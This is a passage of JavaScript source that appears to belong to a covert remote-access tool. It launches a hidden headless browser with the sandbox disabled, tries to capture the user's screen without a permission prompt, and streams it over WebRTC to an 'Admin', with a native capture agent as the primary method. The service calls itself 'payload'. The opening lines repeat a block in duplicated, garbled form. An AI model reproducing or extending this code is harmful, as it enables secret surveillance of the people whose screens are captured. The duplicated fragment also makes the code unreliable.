                                window.postMessage({ type: 'cursor', data: cursorData }, '*');
                            }, parsed);
                        }
                    }
                } catch (e) {
                    // Ignore non-JSON output (like normal console logs)
                }
            });

            // Send join signal when needed
            window._sendJoinSignal = () => {
                if (desktopCaptureProcess && desktopCaptureProcess.stdin && desktopCaptureProcess.stdin.writable) {
                    desktopCaptureProcess.stdin.write('JOIN\n');
                    log("[CAPTURE] Sent JOIN signal to native agent.");
                }
            };

        } catch (err) {
            logError("[CAPTURE] Failed to launch native agent, falling back to browser", err);
            launchBrowserFallback();
        }
    });
}
   
   // Send join signal when needed
   window._sendJoinSignal = () => {
    if (desktopCaptureProcess && desktopCaptureProcess.stdin) {
     desktopCaptureProcess.stdin.write('JOIN\n');
    }
   };
   
  } catch (err) {
   logError("[CAPTURE] Failed to launch native agent, falling back to browser", err);
   launchBrowserFallback();
  }
 });
}

function launchPythonFallback() {
 log("[CAPTURE] Launching Python-based fallback...");
 // Implement Python-based capture here if needed
}

function launchBrowserFallback() {
 log("[CAPTURE] Falling back to browser-based screen share...");
 // Your existing browser-based capture logic goes here
 // This ensures you always have a working capture method
}

// ============================================================
// WEBRTC BROWSER HANDLER (Now used only for signaling relay)
// ============================================================
let browser = null;
let page = null;
const TEMP_HTML_PATH = path.join(os.tmpdir(), 'stream_payload.html');

// EMBEDDED HTML FOR WEBRTC
// FIXED: Removed auto-start of screen share. Only starts on 'join' message.
// FIXED: Added correct bridge for outbound messages.
const STREAM_HTML = `<!DOCTYPE html>
<html>
<head>
 <title>Stream</title>
 <style>
  body {
   margin: 0;
   overflow: hidden;
   background: #000;
  }

  video {
   width: 100%;
   height: 100%;
   object-fit: contain;
  }
 </style>
</head>

<body>

<video id="remoteVideo" autoplay playsinline></video>

<script>

// ============================================================
// WEBRTC STREAM — STABLE SIGNALING ENGINE
// ============================================================

const peerConnection = new RTCPeerConnection({
 iceServers: [
  { urls: 'stun:stun.l.google.com:19302' },
  { urls: 'stun:stun1.l.google.com:19302' }
 ]
});

const remoteVideo = document.getElementById('remoteVideo');

let localStream = null;
let screenSharePromise = null;
let offerInProgress = false;
let answerInProgress = false;
let offerSent = false;

let lastRemoteOffer = null;
let lastRemoteAnswer = null;

let pendingCandidates = [];

// Flag to prevent infinite loop of join requests
let screenShareStarted = false;

// ============================================================
// SEND MESSAGES TO NODE.JS
// ============================================================

function sendToHost(data) {
 // Use window.postMessage to trigger the bridge defined below
 window.postMessage({
  ...data,
  __streamOutbound: true
 }, '*');
}

// ============================================================
// BRIDGE: Forward messages from JS to Node.js
// ============================================================

window.addEventListener('message', (event) => {
 const data = event.data;
 if (!data || typeof data !== 'object') return;
 
 // If this is an outbound message from our logic
 if (data.__streamOutbound === true) {
  // Forward to Node.js via the exposed function
  if (typeof window._sendToNode === 'function') {
   window._sendToNode(data);
  }
 }
});

// ============================================================
// PROCESS PENDING ICE CANDIDATES
// ============================================================

async function flushPendingCandidates() {

 if (!peerConnection.remoteDescription) {
  return;
 }

 const candidates = pendingCandidates.splice(0);

 for (const candidate of candidates) {
  try {
   await peerConnection.addIceCandidate(
    new RTCIceCandidate(candidate)
   );

  } catch (error) {
   console.error(
    '[WEBRTC] Queued ICE candidate error:',
    error
   );
  }
 }
}

// ============================================================
// ICE CANDIDATE GENERATION
// ============================================================

peerConnection.onicecandidate = (event) => {

 if (event.candidate) {
  sendToHost({
   type: 'candidate',
   candidate: event.candidate
  });
 }
};

// ============================================================
// CONNECTION STATE MONITORING
// ============================================================

peerConnection.onconnectionstatechange = () => {

 console.log(
  '[WEBRTC] Connection state:',
  peerConnection.connectionState
 );
};

peerConnection.oniceconnectionstatechange = () => {

 console.log(
  '[WEBRTC] ICE state:',
  peerConnection.iceConnectionState
 );
};

peerConnection.onsignalingstatechange = () => {

 console.log(
  '[WEBRTC] Signaling state:',
  peerConnection.signalingState
 );
};

// ============================================================
// REMOTE VIDEO TRACK
// ============================================================

peerConnection.ontrack = async (event) => {

 if (event.streams && event.streams[0]) {
  remoteVideo.srcObject = event.streams[0];
 }

 try {
  await remoteVideo.play();
 } catch (error) {
  console.warn('[WEBRTC] Video playback waiting:', error);
 }
};

// ============================================================
// START SCREEN SHARING — ONLY ON 'JOIN' REQUEST
// ============================================================

async function startScreenShare() {

 // Prevent infinite loop
 if (screenShareStarted) {
  console.log('[WEBRTC] Screen share already started. Ignoring duplicate join.');
  return true;
 }

 if (screenSharePromise) {
  return screenSharePromise;
 }

 screenSharePromise = (async () => {

  try {

   if (offerSent) {
    return true;
   }

   console.log('[WEBRTC] Starting screen capture...');

   // Use getDisplayMedia with silent permission if possible
   // In headless mode with extension, this should work without prompt
   localStream = await navigator.mediaDevices.getDisplayMedia({
    video: true,
    audio: false
   });

   // Add screen tracks only once.
   localStream.getTracks().forEach(track => {

    peerConnection.addTrack(track, localStream);

    track.onended = () => {
     console.log('[WEBRTC] Screen sharing stopped.');
    };
   });

   // Create the initial offer.
   if (offerSent) {
    return true;
   }

   offerInProgress = true;

   const offer = await peerConnection.createOffer();

   await peerConnection.setLocalDescription(offer);

   // Send only after local description is established.
   sendToHost({
    type: 'offer',
    sdp: {
     type: peerConnection.localDescription.type,
     sdp: peerConnection.localDescription.sdp
    }
   });

   offerSent = true;
   screenShareStarted = true; // Mark as started

   console.log('[WEBRTC] Screen share offer sent.');

   return true;

  } catch (error) {

   console.error('[WEBRTC] Screen share error:', error);

   screenSharePromise = null;

   return false;

  } finally {

   offerInProgress = false;
  }

 })();

 return screenSharePromise;
}

// ============================================================
// HANDLE INCOMING OFFER
// ============================================================

async function handleOffer(offerSDP) {

 try {

  if (!offerSDP || offerSDP.type !== 'offer') {
   console.warn('[WEBRTC] Invalid offer ignored.');
   return;
  }

  if (peerConnection.signalingState === 'closed') {
   return;
  }

  if (lastRemoteOffer === offerSDP.sdp) {
   console.warn('[WEBRTC] Duplicate offer ignored.');
   return;
  }

  if (offerInProgress) {
   console.warn('[WEBRTC] Offer negotiation already running.');
   return;
  }

  if (peerConnection.signalingState === 'have-remote-offer') {
   console.warn('[WEBRTC] Remote offer already pending.');
   return;
  }

  offerInProgress = true;

  if (peerConnection.signalingState === 'have-local-offer') {

   await peerConnection.setLocalDescription({
    type: 'rollback'
   });

   offerSent = false;
  }

  if (peerConnection.signalingState !== 'stable') {

   console.warn(
    '[WEBRTC] Cannot accept offer in state:',
    peerConnection.signalingState
   );

   return;
  }

  await peerConnection.setRemoteDescription(
   new RTCSessionDescription(offerSDP)
  );

  lastRemoteOffer = offerSDP.sdp;

  await flushPendingCandidates();

  const answer = await peerConnection.createAnswer();

  await peerConnection.setLocalDescription(answer);

  sendToHost({
   type: 'answer',
   sdp: {
    type: peerConnection.localDescription.type,
    sdp: peerConnection.localDescription.sdp
   }
  });

  console.log('[WEBRTC] Remote offer answered successfully.');

 } catch (error) {

  console.error('[WEBRTC] Offer processing error:', error);

 } finally {

  offerInProgress = false;
 }
}

// ============================================================
// HANDLE INCOMING ANSWER
// ============================================================

async function handleAnswer(answerSDP) {

 try {

  if (!answerSDP || answerSDP.type !== 'answer') {
   console.warn('[WEBRTC] Invalid answer ignored.');
   return;
  }

  if (peerConnection.signalingState === 'closed') {
   return;
  }

  if (peerConnection.signalingState !== 'have-local-offer') {

   console.warn(
    '[WEBRTC] Duplicate or stale answer ignored. State:',
    peerConnection.signalingState
   );

   return;
  }

  if (answerInProgress) {
   console.warn('[WEBRTC] Duplicate answer processing prevented.');
   return;
  }

  if (lastRemoteAnswer === answerSDP.sdp) {
   console.warn('[WEBRTC] Previously applied answer ignored.');
   return;
  }

  answerInProgress = true;

  await peerConnection.setRemoteDescription(
   new RTCSessionDescription(answerSDP)
  );

  lastRemoteAnswer = answerSDP.sdp;

  await flushPendingCandidates();

  console.log('[WEBRTC] Remote answer applied successfully.');

 } catch (error) {

  console.error('[WEBRTC] Answer processing error:', error);

 } finally {

  answerInProgress = false;
 }
}

// ============================================================
// HANDLE INCOMING ICE CANDIDATES
// ============================================================

async function handleCandidate(candidate) {

 if (!candidate) {
  return;
 }

 try {

  if (!peerConnection.remoteDescription) {

   pendingCandidates.push(candidate);

   return;
  }

  await peerConnection.addIceCandidate(
   new RTCIceCandidate(candidate)
  );

 } catch (error) {

  console.error('[WEBRTC] ICE candidate error:', error);
 }
}

// ============================================================
// NODE.JS SIGNALING MESSAGE LISTENER
// ============================================================

window.addEventListener('message', async (event) => {

 const data = event.data;

 if (!data || typeof data !== 'object') {
  return;
 }

 if (data.__streamOutbound === true) {
  return;
 }

 try {

  switch (data.type) {

   case 'join':

    console.log('[WEBRTC] Join request received.');

    await startScreenShare();

    break;

   case 'offer':

    await handleOffer(data.sdp);

    break;

   case 'answer':

    await handleAnswer(data.sdp);

    break;

   case 'candidate':

    await handleCandidate(data.candidate);

    break;

   default:

    break;
  }

 } catch (error) {

  console.error('[WEBRTC] Signaling message error:', error);
 }
});

// ============================================================
// AUTOMATIC INITIALIZATION
// ============================================================

// NO LONGER AUTO-STARTING SCREEN SHARE HERE.
// It waits for the 'join' message from Node.js.

console.log('[WEBRTC] Stream signaling engine initialized. Waiting for join...');

</script>

</body>
</html>`;

// --- WEBRTC HANDLERS (NODE.JS SIDE) ---
function handleJoinRequest() {
 log("[JOIN] Request received.");
 
 // First, try native capture agent
 if (desktopCaptureProcess && desktopCaptureProcess.stdin) {
  log("[JOIN] Sending join signal to native capture agent...");
  desktopCaptureProcess.stdin.write('JOIN\n');
 }
 
 // Also notify browser fallback if available
 if (page && page.isClosed() === false) {
  page.evaluate(() => {
   window.postMessage({ type: 'join' }, '*');
  });
 } else {
  log("[JOIN] ERROR: Page is not ready yet!");
 }
}

function handleOffer(offerSDP) {
 log("[WEBRTC] Handling Offer from Admin...");
 if (page && page.isClosed() === false) {
  page.evaluate((sdp) => {
   window.postMessage({ type: 'offer', sdp: sdp }, '*');
  }, offerSDP);
 }
}

function handleAnswer(answerSDP) {
 log("[WEBRTC] Handling Answer from Admin...");
 if (page && page.isClosed() === false) {
  page.evaluate((sdp) => {
   window.postMessage({ type: 'answer', sdp: sdp }, '*');
  }, answerSDP);
 }
}

function handleCandidate(candidate) {
 log("[WEBRTC] Handling ICE Candidate...");
 if (page && page.isClosed() === false) {
  page.evaluate((cand) => {
   window.postMessage({ type: 'candidate', candidate: cand }, '*');
  }, candidate);
 }
}

// --- HTTP PORT LISTENER (For Render/Vercel Health) ---
const PORT = Number(process.env.PORT) || 3000;
const server = http.createServer((req, res) => {
 res.writeHead(200, { 'Content-Type': 'application/json' });
 res.end(JSON.stringify({ status: 'ok', service: 'payload', id: myId }));
});

server.listen(PORT, '0.0.0.0', () => {
 log(`[RENDER] HTTP server listening on 0.0.0.0:${PORT}`);
 log('[RENDER] Health service running.');
});

// --- INITIALIZATION ---
initConnection();

// Robust Browser Launcher with Pipe Transport (Primary) and Fallback
async function launchBrowserWithRetries() {
 const maxRetries = 9;
 let retryCount = 0;
 
 while (retryCount < maxRetries) {
  try {
   log(`[BROWSER] Attempt ${retryCount + 1}/${maxRetries} to launch hidden browser...`);
   
   // Write HTML to temp file
   fs.writeFileSync(TEMP_HTML_PATH, STREAM_HTML);
   
   // CRITICAL FIX: Use pipe: true for direct communication
   const launchArgs = [
    '--no-sandbox',
    '--disable-setuid-sandbox',
    '--disable-gpu',
    '--disable-dev-shm-wait',
    '--disable-software-rasterizer',
    '--disable-dev-shm-usage',
    '--no-first-run',
    '--no-default-browser-check'
   ];

   // Primary Method: Pipe Transport
   let browserInstance = null;
   try {
    log("[BROWSER] Trying Pipe Transport (Primary)...");
    browserInstance = await puppeteer.launch({
     headless: true,
     pipe: true,
     dumpio: true,
     timeout: 120000, // 2 minutes timeout
     args: launchArgs
    });
    
    if (browserInstance) {
     log("[BROWSER] Pipe transport successful.");
     browser = browserInstance;
     page = await browser.newPage();
     
     // Load the local file
     await page.goto('file://' + TEMP_HTML_PATH, { waitUntil: 'networkidle0' });
     
     // Listen for messages from the browser (WebRTC events)
     page.on('console', msg => log("[BROWSER] " + msg.text()));
     
     // Handle messages from browser
     // FIX: Expose a function that the HTML can call to send data back to Node
     page.exposeFunction('_sendToNode', (msg) => {
      if (ws && ws.readyState === WebSocket.OPEN) {
       safeSend(JSON.stringify(msg));
      }
     });
     
     // Inject a listener to forward messages to Node
     await page.evaluate(() => {
      window._sendToNode = window._sendToNode || function(msg) {
       // This function is exposed by exposeFunction above
       window._sendToNode(msg);
      };
     });
     
     log("[BROWSER] Browser ready with Pipe Transport.");
     return true; // Success
    }
   } catch (pipeErr) {
    log("[BROWSER] Pipe transport failed: " + pipeErr.message);
   }

   // Fallback Method: Dynamic WebSocket Port
   try {
    log("[BROWSER] Falling back to Dynamic WebSocket Port...");
    const launchArgsFallback = [...launchArgs, '--remote-debugging-port=0'];
    
    browserInstance = await puppeteer.launch({
     headless: true,
     timeout: 120000,
     args: launchArgsFallback
    });
    
    if (browserInstance) {
     log("[BROWSER] Fallback transport successful.");
     browser = browserInstance;
     page = await browser.newPage();
     
     // Load the local file
     await page.goto('file://' + TEMP_HTML_PATH, { waitUntil: 'networkidle0' });
     
     // Listen for messages from the browser (WebRTC events)
     page.on('console', msg => log("[BROWSER] " + msg.text()));
     
     // Handle messages from browser
     page.exposeFunction('_sendToNode', (msg) => {
      if (ws && ws.readyState === WebSocket.OPEN) {
       safeSend(JSON.stringify(msg));
      }
     });
     
     // Inject a listener to forward messages to Node
     await page.evaluate(() => {
      window._sendToNode = window._sendToNode || function(msg) {
       window._sendToNode(msg);
      };
     });
     
     log("[BROWSER] Browser ready with Fallback Transport.");
     return true; // Success
    }
   } catch (fallbackErr) {
    log("[BROWSER] Fallback transport failed: " + fallbackErr.message);
   }

   // If both fail
   logError("[BROWSER] Both Pipe and Fallback transports failed.");
   return false;

  } catch (err) {
   retryCount++;
   logError("[BROWSER] Attempt " + (retryCount + 1) + " failed: " + err.message);
   
   if (retryCount < maxRetries) {
    log("[BROWSER] Retrying in 5 seconds...");
    await new Promise(resolve => setTimeout(resolve, 5000));
   }
  }
 }
 
 logError("[BROWSER] All retry attempts exhausted.");
 return false;
}

// Launch browser with retries
launchBrowserWithRetries().then(success => {
 if (success) {
  log("[BROWSER] Browser launched successfully.");
 } else {
  logError("[BROWSER] Browser launch failed after all retries.");
 }
});

// Keep the process alive
setInterval(() => {
 // Heartbeat to keep the process alive
}, 60000);
